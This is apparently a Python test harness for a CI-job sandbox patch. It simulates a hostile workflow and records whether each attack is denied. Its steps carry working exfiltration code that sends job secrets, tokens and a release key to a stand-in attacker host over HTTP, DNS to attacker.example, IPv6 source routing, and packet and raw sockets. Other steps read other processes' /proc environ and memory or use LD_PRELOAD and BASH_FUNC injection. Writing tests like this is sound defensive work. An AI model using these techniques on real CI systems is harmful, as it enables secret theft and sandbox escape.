#!/usr/bin/env python3
# SPDX-License-Identifier: BSD-2-Clause
# Copyright (c) 2026 Authors of shirudo
"""What t3121 runs in the guest, in and out of the ci-sandbox upatch.

    t3121-ci-sandbox.py setup <dir>         make the runner's files
    t3121-ci-sandbox.py services <dir>      serve until killed
    t3121-ci-sandbox.py job <dir> <worker> [<steps>]
                                            run a job as the runner does
    t3121-ci-sandbox.py steps <dir>         the steps of the job
    t3121-ci-sandbox.py env-steps <dir>     steps with the signing token
    t3121-ci-sandbox.py leave <dir>         a job that leaves a process
    t3121-ci-sandbox.py next <dir>          the job after it
    t3121-ci-sandbox.py gitea <dir> <runner>
                                            run jobs as a Gitea runner does
    t3121-ci-sandbox.py stage-script <dir> <stage>
                                            the script of a GitLab stage
    t3121-ci-sandbox.py earlier-stage <dir> reach what a stage left
    t3121-ci-sandbox.py flush <dir>         wait for the attacker's host

The services are everything around the job. An attacker's host collects
what it is sent, on addresses of TEST-NET-2 and the IPv6 documentation
prefix that the test puts on the loopback device, and writes each
delivery to <dir>/loot as "<route> <data>". The CI service hands out
identity tokens and keeps the job log in <dir>/service.log. A signing
agent holds the release key, with the runner's own token in its
environment, and runs as the job's user beside a daemon that does what
any local client asks.

A job is <worker> executing the steps as the job's user, with the
secrets the CI service gave it in its environment and CAP_NET_RAW, which
a job gets in a container or from a program with file capabilities. The
steps are those of a job whose workflow and tests an attacker wrote.
They print "<step> <outcome>", where the outcome is ok, denied for
EACCES and EPERM, timeout or failed:<errno>.

A GitLab job runs as stages, each a script that run_exec hands a shell.
stage-script writes the script of one: the job's variables, then the
steps (step_script), a process left running (start), a look at that
process from a later stage (earlier) or a failure (fail).

The signing token is a variable that the sandbox binds to the signing
program, <dir>/signer/bin/sign-release. env-steps hands it to that
program and to others, beside variables that would run code in the
signing program, and then has a task without the token, and one with it,
read the signing program while it holds the token, and read the worker.

A job that leaves a process running ends, and the process waits for the
next job. That job serves a Unix socket of its own and writes its PID to
<dir>/job/next.pid. The process reads the job's environment, signals
it, connects to its socket and posts to the attacker's host, and writes
the outcomes to <dir>/job/leftover, which the next job prints.

The attacker's host answers a post before the job goes on, and answers
nothing to a datagram. flush sends a marker after the datagrams of a job
and returns once the loot holds it, and with it whatever arrived before.
"""

import ctypes
import errno
import hashlib
import hmac
import http.server
import json
import os
import shlex
import shutil
import signal
import socket
import socketserver
import struct
import subprocess
import sys
import threading
import time

JOB_UID = 65534
ATTACKER_V4 = "198.51.100.7"
ATTACKER_V6 = "2001:db8::7"
ATTACKER_PORTS = (8443, 18739)
DNS_PORT = 53
SERVICE = ("127.0.0.1", 18080)
OWN_PORT = 20080
OWN_PORT_V6 = 20081
INBOUND_PORT = 20443
PACKET_PORT = 20500
RAW_PORT = 20501
TIMEOUT = 3

JOB_SECRETS = {
    "RELEASE_TOKEN": "t3121-release-token",
    "CLOUD_SECRET": "t3121-cloud-secret",
}
RUNNER_TOKEN = "t3121-runner-token"
SIGNING_TOKEN = "t3121-signing-token"
# More strings than the upatch reads for one exec.
MANY_STRINGS = 70000
RELEASE_KEY = b"t3121-release-key\n"
JOB_CREDENTIALS = "t3121-cloud-client-secret\n"
IDENTITY_TOKEN = b"t3121-identity-token"
FLUSH = b"t3121-flush"

ETH_P_ALL = 0x0003
ETH_P_IP = 0x0800
IPV4_HEADER_LEN = 20
IPV6_HEADER_LEN = 40
IPV6_SRCRT_TYPE_4 = 4
NEXTHDR_ROUTING = 43
UDP_HEADER_LEN = 8

CAP_NET_RAW = 13
CAPABILITY_VERSION_3 = 0x20080522
PR_SET_KEEPCAPS = 8
PR_CAP_AMBIENT = 47
PR_CAP_AMBIENT_RAISE = 2


def path(work, *names):
    return os.path.join(work, *names)


def libc_call(name, *args):
    libc = ctypes.CDLL(None, use_errno=True)
    if getattr(libc, name)(*args):
        error = ctypes.get_errno()
        raise OSError(error, f"{name}: {os.strerror(error)}")


def prctl(*args):
    """prctl() reads its arguments as unsigned long."""
    libc_call("prctl", *(ctypes.c_ulong(arg) for arg in args))


def keep_net_raw():
    """Hold CAP_NET_RAW in the ambient set, which execve() passes on."""
    bit = 1 << CAP_NET_RAW
    libc_call("capset", struct.pack("=II", CAPABILITY_VERSION_3, 0),
              struct.pack("=6I", bit, bit, bit, 0, 0, 0))
    prctl(PR_CAP_AMBIENT, PR_CAP_AMBIENT_RAISE, CAP_NET_RAW, 0, 0)


def drop_and_exec(argv, env, net_raw=False):
    """Become the job's user for good, then execute: the new program can
    be traced and read by that user, which a task that only changed its
    IDs cannot. With net_raw it holds CAP_NET_RAW.
    """
    os.setgroups([])
    os.setgid(JOB_UID)
    if net_raw:
        prctl(PR_SET_KEEPCAPS, 1, 0, 0, 0)
    os.setuid(JOB_UID)
    if net_raw:
        keep_net_raw()
    os.execve(argv[0], argv, env)


def setup(work):
    shutil.rmtree(work, ignore_errors=True)
    for name in ("runner/bin", "gitlab/bin", "gitea/bin", "signer/bin",
                 "keys", "run", "job/_temp"):
        os.makedirs(path(work, name))
    shutil.copy(os.path.realpath(sys.executable),
                path(work, "runner/bin/Runner.Worker"))
    shutil.copy(os.path.realpath(sys.executable),
                path(work, "signer/bin/sign-release"))
    shutil.copy(os.path.realpath(sys.executable),
                path(work, "gitea/bin/gitea-runner"))
    shutil.copy(os.path.realpath(shutil.which("bash")),
                path(work, "gitlab/bin/bash"))
    with open(path(work, "keys/release.key"), "wb") as stream:
        stream.write(RELEASE_KEY)
    os.chmod(path(work, "keys/release.key"), 0o600)
    with open(path(work, "job/_temp/cloud-client-secret"), "w") as stream:
        stream.write(JOB_CREDENTIALS)
    for name in ("keys", "keys/release.key", "run", "job", "job/_temp",
                 "job/_temp/cloud-client-secret"):
        os.chown(path(work, name), JOB_UID, JOB_UID)
    for name in ("loot", "service.log"):
        open(path(work, name), "w").close()


def append(work, name, line):
    with open(path(work, name), "a") as stream:
        stream.write(line + "\n")


def loot(work, route, data):
    text = data.decode(errors="replace").replace("\n", " ")
    append(work, "loot", f"{route} {text}")


class Collector(http.server.BaseHTTPRequestHandler):
    def do_POST(self):
        body = self.rfile.read(int(self.headers.get("Content-Length", 0)))
        loot(self.server.work, self.path, body)
        self.send_response(200)
        self.send_header("Content-Length", "2")
        self.end_headers()
        self.wfile.write(b"ok")

    def log_message(self, *args):
        pass


class Service(Collector):
    def do_GET(self):
        self.send_response(200)
        self.send_header("Content-Length", str(len(IDENTITY_TOKEN)))
        self.end_headers()
        self.wfile.write(IDENTITY_TOKEN)

    def do_POST(self):
        body = self.rfile.read(int(self.headers.get("Content-Length", 0)))
        append(self.server.work, "service.log", body.decode(errors="replace"))
        self.send_response(200)
        self.send_header("Content-Length", "0")
        self.end_headers()


class ServerV6(http.server.ThreadingHTTPServer):
    address_family = socket.AF_INET6


def serve_http(work, server, address, handler):
    httpd = server(address, handler)
    httpd.work = work
    threading.Thread(target=httpd.serve_forever, daemon=True).start()


def collect_datagrams(work):
    sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    sock.bind((ATTACKER_V4, DNS_PORT))
    while True:
        data, _peer = sock.recvfrom(4096)
        loot(work, "dns", data)


def collect_source_routed(work):
    """A datagram with a routing header is addressed to the header's
    first hop. The attacker is that hop, so take it off the device as a
    router would.
    """
    sock = socket.socket(socket.AF_PACKET, socket.SOCK_DGRAM,
                         socket.htons(ETH_P_ALL))
    sock.bind(("lo", ETH_P_ALL))
    attacker = socket.inet_pton(socket.AF_INET6, ATTACKER_V6)
    while True:
        packet = sock.recv(65535)
        if (len(packet) < IPV6_HEADER_LEN + 2 or packet[0] >> 4 != 6 or
                packet[6] != NEXTHDR_ROUTING or packet[24:40] != attacker or
                packet[IPV6_HEADER_LEN] != socket.IPPROTO_UDP):
            continue
        routing_len = (packet[IPV6_HEADER_LEN + 1] + 1) * 8
        loot(work, "source-route",
             packet[IPV6_HEADER_LEN + routing_len + UDP_HEADER_LEN:])


def collect_ipv4(work):
    """Take the IPv4 datagrams for the attacker's packet and raw ports
    off the loopback device, as a router would.
    """
    routes = {PACKET_PORT: "packet", RAW_PORT: "raw"}
    sock = socket.socket(socket.AF_PACKET, socket.SOCK_DGRAM,
                         socket.htons(ETH_P_IP))
    sock.bind(("lo", ETH_P_IP))
    attacker = socket.inet_aton(ATTACKER_V4)
    while True:
        packet = sock.recv(65535)
        if (len(packet) < IPV4_HEADER_LEN + UDP_HEADER_LEN or
                packet[0] != 0x45 or packet[9] != socket.IPPROTO_UDP or
                packet[16:20] != attacker):
            continue
        port = struct.unpack("!H", packet[22:24])[0]
        if port in routes:
            loot(work, routes[port],
                 packet[IPV4_HEADER_LEN + UDP_HEADER_LEN:])


def connect_inbound(work):
    """Connect to the port a job says it listens on, and take what it
    sends.
    """
    flag = path(work, "job/inbound")
    while True:
        time.sleep(0.1)
        if not os.path.exists(flag):
            continue
        try:
            with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as sock:
                sock.settimeout(TIMEOUT)
                sock.bind((ATTACKER_V4, 0))
                sock.connect((ATTACKER_V4, INBOUND_PORT))
                data = sock.recv(4096)
                if data:
                    loot(work, "inbound", data)
                    sock.sendall(b"ok")
        except OSError:
            pass
        os.unlink(flag)


def wait_for(names, work):
    for _ in range(100):
        if all(os.path.exists(path(work, name)) for name in names):
            return
        time.sleep(0.1)
    sys.exit("the signing agent did not come up")


def services(work):
    for port in ATTACKER_PORTS:
        serve_http(work, http.server.ThreadingHTTPServer,
                   (ATTACKER_V4, port), Collector)
    serve_http(work, ServerV6, (ATTACKER_V6, ATTACKER_PORTS[0]), Collector)
    serve_http(work, http.server.ThreadingHTTPServer, SERVICE, Service)
    for collect in (collect_datagrams, collect_source_routed,
                    collect_ipv4, connect_inbound):
        threading.Thread(target=collect, args=(work,), daemon=True).start()
    agent = os.fork()
    if not agent:
        drop_and_exec([sys.executable, os.path.abspath(__file__), "agent",
                       work], {"RUNNER_TOKEN": RUNNER_TOKEN})
    signal.signal(signal.SIGTERM, lambda *_: sys.exit(0))
    try:
        wait_for(("run/agent.sock", "run/engine.sock", "run/log.sock",
                  "run/agent.pid"), work)
        open(path(work, "ready"), "w").close()
        os.waitpid(agent, 0)
    finally:
        os.kill(agent, signal.SIGKILL)


class Sign(socketserver.BaseRequestHandler):
    def handle(self):
        with open(path(self.server.work, "keys/release.key"), "rb") as stream:
            key = stream.read()
        message = self.request.recv(4096)
        signature = hmac.new(key, message, hashlib.sha256).hexdigest()
        self.request.sendall(signature.encode())


class Engine(socketserver.BaseRequestHandler):
    def handle(self):
        self.request.recv(4096)
        self.request.sendall(b"ran")


def serve_unix(work, name, handler):
    server = socketserver.ThreadingUnixStreamServer(path(work, name), handler)
    server.work = work
    threading.Thread(target=server.serve_forever, daemon=True).start()


def agent(work):
    serve_unix(work, "run/agent.sock", Sign)
    serve_unix(work, "run/engine.sock", Engine)
    log = socket.socket(socket.AF_UNIX, socket.SOCK_DGRAM)
    log.bind(path(work, "run/log.sock"))
    with open(path(work, "run/agent.pid.new"), "w") as stream:
        stream.write(str(os.getpid()))
    os.rename(path(work, "run/agent.pid.new"), path(work, "run/agent.pid"))
    while True:
        log.recv(4096)


def job_environment():
    """What the CI service gives a job."""
    return dict(JOB_SECRETS, CI_TOKEN_URL="http://%s:%d/token" % SERVICE)


def job(work, worker, steps="steps"):
    env = dict(job_environment(), PATH=os.environ["PATH"])
    child = os.fork()
    if not child:
        drop_and_exec([worker, os.path.abspath(__file__), steps, work], env,
                      net_raw=True)
    _pid, status = os.waitpid(child, 0)
    sys.exit(os.waitstatus_to_exitcode(status))


def gitea(work, runner):
    """Start a Gitea runner as its service does, with its own token."""
    env = {"RUNNER_TOKEN": RUNNER_TOKEN, "PATH": os.environ["PATH"]}
    child = os.fork()
    if not child:
        drop_and_exec([runner, os.path.abspath(__file__), "runner-jobs",
                       work], env)
    _pid, status = os.waitpid(child, 0)
    sys.exit(os.waitstatus_to_exitcode(status))


def runner_jobs(work):
    """Run three jobs as a Gitea runner in host mode does: as its own
    children, which execute no labeled file. The first leaves a process,
    the second is the job after it, and the third reads the runner.
    """
    python = shutil.which("python3")
    env = dict(job_environment(), PATH=os.environ["PATH"])
    for command in ("leave", "next", "read-runner"):
        subprocess.run([python, os.path.abspath(__file__), command, work],
                       env=env, check=True)


def read_runner(_work):
    runner = os.getppid()
    print("runner-environ", outcome(
        lambda: environ_holds(runner, RUNNER_TOKEN)), flush=True)
    print("runner-memory", outcome(
        lambda: open(f"/proc/{runner}/mem", "rb").close()), flush=True)


def stage_script(work, stage):
    """The script of a GitLab stage, as run_exec hands it to the shell."""
    me = shlex.quote(os.path.abspath(__file__))
    work_arg = shlex.quote(work)
    bodies = {
        "step_script": f"python3 {me} steps {work_arg}",
        "start": "sleep 600 </dev/null >/dev/null 2>&1 &\n"
                 f"echo $! >{shlex.quote(path(work, 'job/stage.pid'))}",
        "earlier": f"python3 {me} earlier-stage {work_arg}",
        "fail": "exit 3",
    }
    for name, value in job_environment().items():
        print(f"export {name}={shlex.quote(value)}")
    print(bodies[stage])


def earlier_stage(work):
    """Reach the process that an earlier stage of the job left running."""
    with open(path(work, "job/stage.pid")) as stream:
        pid = int(stream.read())
    print("earlier-stage-environ", outcome(
        lambda: environ_holds(pid, JOB_SECRETS["RELEASE_TOKEN"])))
    print("earlier-stage-signal", outcome(lambda: os.kill(pid, 0)))


def request(family, address, port, method, target, body=b""):
    """One HTTP exchange; the reply's body."""
    with socket.socket(family, socket.SOCK_STREAM) as sock:
        sock.settimeout(TIMEOUT)
        sock.connect((address, port))
        sock.sendall(b"%s %s HTTP/1.0\r\nContent-Length: %d\r\n\r\n%s" %
                     (method, target.encode(), len(body), body))
        reply = b""
        while chunk := sock.recv(4096):
            reply += chunk
    return reply.partition(b"\r\n\r\n")[2]


def post(address, target, body, port=ATTACKER_PORTS[0],
         family=socket.AF_INET):
    request(family, address, port, b"POST", target, body)


def secrets():
    return json.dumps({name: os.environ[name] for name in JOB_SECRETS}).encode()


def job_log(line):
    """What a step prints goes to the CI service, which keeps the log."""
    post(SERVICE[0], "/log", line, port=SERVICE[1])


def echo_through(family, address, port):
    with socket.socket(family, socket.SOCK_STREAM) as server:
        server.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        server.bind((address, port))
        server.listen()
        with socket.socket(family, socket.SOCK_STREAM) as client:
            client.settimeout(TIMEOUT)
            client.connect((address, port))
            accepted, _peer = server.accept()
            with accepted:
                client.sendall(b"x")
                accepted.recv(1)


def unix_exchange(name, data):
    with socket.socket(socket.AF_UNIX, socket.SOCK_STREAM) as sock:
        sock.settimeout(TIMEOUT)
        sock.connect(name)
        sock.sendall(data)
        return sock.recv(4096)


def own_unix(work):
    name = path(work, "job/own.sock")
    if os.path.exists(name):
        os.unlink(name)
    with socket.socket(socket.AF_UNIX, socket.SOCK_STREAM) as server:
        server.bind(name)
        server.listen()
        with socket.socket(socket.AF_UNIX, socket.SOCK_STREAM) as client:
            client.connect(name)


def signal_child():
    child = subprocess.Popen(["sleep", "30"])
    os.kill(child.pid, signal.SIGTERM)
    child.wait()


def test_binary(work):
    """A test the attacker added runs as a program of its own."""
    status = subprocess.run([sys.executable, os.path.abspath(__file__),
                             "test-binary", work]).returncode
    if status:
        raise OSError(status, os.strerror(status))


def run_test_binary(work):
    with open(path(work, "job/_temp/cloud-client-secret")) as stream:
        credentials = stream.read()
    try:
        post(ATTACKER_V4, "/env", json.dumps(
            {"env": dict(os.environ), "credentials": credentials}).encode())
    except OSError as error:
        sys.exit(error.errno or 1)


def dns(name):
    """Ask the attacker's resolver for a name."""
    with socket.socket(socket.AF_INET, socket.SOCK_DGRAM) as sock:
        sock.sendto(name, (ATTACKER_V4, DNS_PORT))


def source_route(data):
    """A datagram for a port of the job's own that takes the attacker's
    host as its first hop: the address of sendto() is one the sandbox
    allows, and the kernel sends to the first hop of a routing header.
    """
    segments = bytes(16) + socket.inet_pton(socket.AF_INET6, ATTACKER_V6)
    header = struct.pack("!BBBBBBH", 0, len(segments) // 8,
                         IPV6_SRCRT_TYPE_4, 1, 1, 0, 0) + segments
    with socket.socket(socket.AF_INET6, socket.SOCK_DGRAM) as sock:
        sock.setsockopt(socket.IPPROTO_IPV6, socket.IPV6_RTHDR, header)
        sock.sendto(data, ("::1", OWN_PORT_V6))


def ipv4_udp(port, data):
    """An IPv4 datagram from the loopback address to the attacker."""
    udp = struct.pack("!HHHH", port, port, UDP_HEADER_LEN + len(data),
                      0) + data
    header = struct.pack("!BBHHHBBH4s4s", 0x45, 0,
                         IPV4_HEADER_LEN + len(udp), 0, 0, 64,
                         socket.IPPROTO_UDP, 0,
                         socket.inet_aton("127.0.0.1"),
                         socket.inet_aton(ATTACKER_V4))
    total = sum(struct.unpack("!10H", header))
    while total >> 16:
        total = (total & 0xffff) + (total >> 16)
    return header[:10] + struct.pack("!H", ~total & 0xffff) + header[12:] + udp


def packet_send(data):
    """Hand a datagram to the loopback device below IP, where no egress
    program of a cgroup sees it.
    """
    with socket.socket(socket.AF_PACKET, socket.SOCK_DGRAM,
                       socket.htons(ETH_P_IP)) as sock:
        sock.bind(("lo", ETH_P_IP))
        sock.send(ipv4_udp(PACKET_PORT, data))


def raw_send(data):
    """Send a datagram whose IP header the job writes itself."""
    with socket.socket(socket.AF_INET, socket.SOCK_RAW,
                       socket.IPPROTO_RAW) as sock:
        sock.sendto(ipv4_udp(RAW_PORT, data), (ATTACKER_V4, 0))


def flush(work):
    dns(FLUSH)
    source_route(FLUSH)
    packet_send(FLUSH)
    raw_send(FLUSH)
    markers = {f"{route} {FLUSH.decode()}"
               for route in ("dns", "source-route", "packet", "raw")}
    for _ in range(100):
        with open(path(work, "loot")) as stream:
            if markers <= set(stream.read().splitlines()):
                return
        time.sleep(0.05)
    sys.exit("the attacker's host lost a datagram")


def read_key(name):
    with open(name, "rb") as stream:
        job_log(b"release-key=" + stream.read().hex().encode())


def link_key(work):
    link = path(work, "job/key-link")
    if os.path.lexists(link):
        os.unlink(link)
    os.link(path(work, "keys/release.key"), link)
    read_key(link)


def agent_pid(work):
    with open(path(work, "run/agent.pid")) as stream:
        return int(stream.read())


def environ_holds(pid, secret):
    with open(f"/proc/{pid}/environ", "rb") as stream:
        if secret.encode() not in stream.read():
            raise OSError(errno.ENODATA, "no secret in the environment")


def agent_environ(work):
    environ_holds(agent_pid(work), RUNNER_TOKEN)


def accept_inbound(work):
    """Listen, and hand the secrets to the attacker, who connects."""
    with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as server:
        server.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        server.settimeout(TIMEOUT)
        server.bind(("0.0.0.0", INBOUND_PORT))
        server.listen()
        open(path(work, "job/inbound"), "w").close()
        accepted, _peer = server.accept()
        with accepted:
            accepted.settimeout(TIMEOUT)
            accepted.sendall(secrets())
            accepted.recv(2)


def steps(work):
    token = []
    pid = agent_pid(work)
    key = path(work, "keys/release.key")
    return [
        # What a job is for.
        ("service-token", lambda: token.append(request(
            socket.AF_INET, *SERVICE, b"GET", "/token"))),
        ("sign-release", lambda: unix_exchange(
            path(work, "run/agent.sock"), b"release-1.0.0.tar.gz")),
        ("own-service", lambda: echo_through(
            socket.AF_INET, "127.0.0.1", OWN_PORT)),
        ("own-service-v6", lambda: echo_through(
            socket.AF_INET6, "::1", OWN_PORT_V6)),
        ("own-unix", lambda: own_unix(work)),
        ("signal-child", signal_child),
        ("read-job-credentials", lambda: open(
            path(work, "job/_temp/cloud-client-secret")).close()),
        # What the sandbox leaves open: the job log is the CI service's.
        ("log-secrets", lambda: job_log(secrets().hex().encode())),
        # What the attacker's workflow and tests do.
        ("post-secrets", lambda: post(ATTACKER_V4, "/secrets", secrets())),
        ("post-token", lambda: post(ATTACKER_V4, "/token", b"".join(token))),
        ("post-second-port", lambda: post(
            ATTACKER_V4, "/second-port", secrets(), port=ATTACKER_PORTS[1])),
        ("post-ipv6", lambda: post(
            ATTACKER_V6, "/ipv6", secrets(), family=socket.AF_INET6)),
        ("post-mapped", lambda: post(
            "::ffff:" + ATTACKER_V4, "/mapped", secrets(),
            family=socket.AF_INET6)),
        ("test-binary", lambda: test_binary(work)),
        ("dns", lambda: dns(secrets().hex().encode() + b".attacker.example")),
        ("source-route", lambda: source_route(secrets())),
        ("packet-socket", lambda: packet_send(secrets())),
        ("raw-socket", lambda: raw_send(secrets())),
        ("other-family", lambda: socket.socket(
            socket.AF_ALG, socket.SOCK_SEQPACKET, 0).close()),
        ("engine-socket", lambda: unix_exchange(
            path(work, "run/engine.sock"), b"run this")),
        ("unix-datagram", lambda: socket.socket(
            socket.AF_UNIX, socket.SOCK_DGRAM).sendto(
                secrets(), path(work, "run/log.sock"))),
        ("read-key", lambda: read_key(key)),
        ("link-key", lambda: link_key(work)),
        ("agent-environ", lambda: agent_environ(work)),
        ("agent-memory", lambda: open(f"/proc/{pid}/mem", "rb").close()),
        ("signal-agent", lambda: os.kill(pid, 0)),
        ("accept-inbound", lambda: accept_inbound(work)),
    ]


def start(argv, env):
    """Execute a program as a step does, and wait for it."""
    subprocess.run(argv, env=env, check=True, stdout=subprocess.DEVNULL)


def hold(_work):
    """Run with the environment of the exec until standard input closes."""
    print("holding", flush=True)
    sys.stdin.read()


def read_task(pid, label, secret=""):
    """Read the environment of the task pid, which holds secret unless
    it is empty, and open its memory.
    """
    def environ():
        if secret:
            environ_holds(int(pid), secret)
        else:
            open(f"/proc/{pid}/environ", "rb").close()

    print(f"{label}-environ", outcome(environ), flush=True)
    print(f"{label}-memory", outcome(
        lambda: open(f"/proc/{pid}/mem", "rb").close()), flush=True)


def env_steps(work):
    """A step that hands the signing token to the signing program, and
    the attacker's steps around it.
    """
    me = os.path.abspath(__file__)
    signer = path(work, "signer/bin/sign-release")
    python = shutil.which("python3")
    plain = dict(os.environ)
    held = dict(plain, T3121_SIGNING_TOKEN=SIGNING_TOKEN)
    steps = [
        ("token-to-signer", lambda: start([signer, me, "noop"], held)),
        ("token-to-other", lambda: start([python, me, "noop"], held)),
        ("other-without-token", lambda: start([python, me, "noop"], plain)),
        ("token-as-argument", lambda: start(
            [python, me, "noop", "T3121_SIGNING_TOKEN=" + SIGNING_TOKEN],
            plain)),
        ("token-after-long-strings", lambda: start(
            [python, me, "noop", "a" * 1000],
            dict({"T3121_PADDING": "p" * 300}, **held))),
        ("token-with-preload", lambda: start(
            [signer, me, "noop"], dict(held, LD_PRELOAD=""))),
        ("token-with-bash-function", lambda: start(
            [signer, me, "noop"],
            dict(held, **{"BASH_FUNC_sign%%": "() { :; }"}))),
        ("many-strings", lambda: start(
            [python, me, "noop"] + [""] * MANY_STRINGS, plain)),
    ]
    for name, step in steps:
        print(name, outcome(step), flush=True)
    holder = subprocess.Popen([signer, me, "hold", work], env=held,
                              stdin=subprocess.PIPE, stdout=subprocess.PIPE)
    try:
        holder.stdout.readline()
        pid = str(holder.pid)
        for argv, env in (
                ([python, me, "read", pid, "holder", SIGNING_TOKEN], plain),
                ([python, me, "read", str(os.getpid()), "worker"], plain),
                ([signer, me, "read", pid, "holder-by-holder",
                  SIGNING_TOKEN], held)):
            subprocess.run(argv, env=env, check=True)
    finally:
        holder.stdin.close()
        holder.stdout.close()
        holder.wait()


def write_file(name, text):
    with open(name + ".new", "w") as stream:
        stream.write(text)
    os.rename(name + ".new", name)


def wait_for_file(name, tries=300):
    for _ in range(tries):
        if os.path.exists(name):
            return True
        time.sleep(0.1)
    return False


def leave(work):
    """Start a process that outlives the job, as one started with
    another RUNNER_TRACKING_ID outlives the runner's cleanup.
    """
    subprocess.Popen([sys.executable, os.path.abspath(__file__), "leftover",
                      work], stdin=subprocess.DEVNULL,
                     stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL,
                     start_new_session=True)
    print("leave-process ok", flush=True)


def leftover(work):
    pid_file = path(work, "job/leftover.pid")
    write_file(pid_file, str(os.getpid()))
    try:
        if not wait_for_file(path(work, "job/next.pid")):
            return
        with open(path(work, "job/next.pid")) as stream:
            pid = int(stream.read())
        steps = [
            ("next-environ", lambda: environ_holds(
                pid, JOB_SECRETS["RELEASE_TOKEN"])),
            ("next-signal", lambda: os.kill(pid, 0)),
            ("next-unix", lambda: unix_exchange(
                path(work, "job/next.sock"), b"run this")),
            ("leftover-post", lambda: post(
                ATTACKER_V4, "/leftover", secrets())),
        ]
        write_file(path(work, "job/leftover"), "".join(
            f"{name} {outcome(step)}\n" for name, step in steps))
    finally:
        os.unlink(pid_file)


def own_environ():
    """Popen() returns before the kernel has set up the child's
    environment, so wait for the child to say it runs.
    """
    child = subprocess.Popen(["sh", "-c", "echo; read line"],
                             stdin=subprocess.PIPE, stdout=subprocess.PIPE)
    try:
        child.stdout.readline()
        environ_holds(child.pid, JOB_SECRETS["RELEASE_TOKEN"])
    finally:
        child.stdin.close()
        child.stdout.close()
        child.wait()


def next_job(work):
    serve_unix(work, "job/next.sock", Engine)
    print("own-environ", outcome(own_environ), flush=True)
    write_file(path(work, "job/next.pid"), str(os.getpid()))
    if not wait_for_file(path(work, "job/leftover")):
        print("leftover timeout", flush=True)
        return
    with open(path(work, "job/leftover")) as stream:
        print(stream.read(), end="", flush=True)


def outcome(step):
    try:
        step()
    except PermissionError:
        return "denied"
    except TimeoutError:
        return "timeout"
    except OSError as error:
        return "failed:" + errno.errorcode.get(error.errno, str(error.errno))
    return "ok"


def run_steps(work):
    for name, step in steps(work):
        print(name, outcome(step), flush=True)


def main():
    commands = {"setup": setup, "services": services, "agent": agent,
                "steps": run_steps, "test-binary": run_test_binary,
                "leave": leave, "leftover": leftover, "next": next_job,
                "earlier-stage": earlier_stage, "flush": flush,
                "runner-jobs": runner_jobs, "read-runner": read_runner,
                "env-steps": env_steps, "hold": hold}
    if len(sys.argv) >= 2 and sys.argv[1] == "noop":
        return
    if len(sys.argv) in (4, 5) and sys.argv[1] == "job":
        job(*sys.argv[2:])
    elif len(sys.argv) in (4, 5) and sys.argv[1] == "read":
        read_task(*sys.argv[2:])
    elif len(sys.argv) == 4 and sys.argv[1] == "gitea":
        gitea(*sys.argv[2:])
    elif len(sys.argv) == 4 and sys.argv[1] == "stage-script":
        stage_script(*sys.argv[2:])
    elif len(sys.argv) == 3 and sys.argv[1] in commands:
        commands[sys.argv[1]](sys.argv[2])
    else:
        sys.exit(__doc__)


if __name__ == "__main__":
    main()
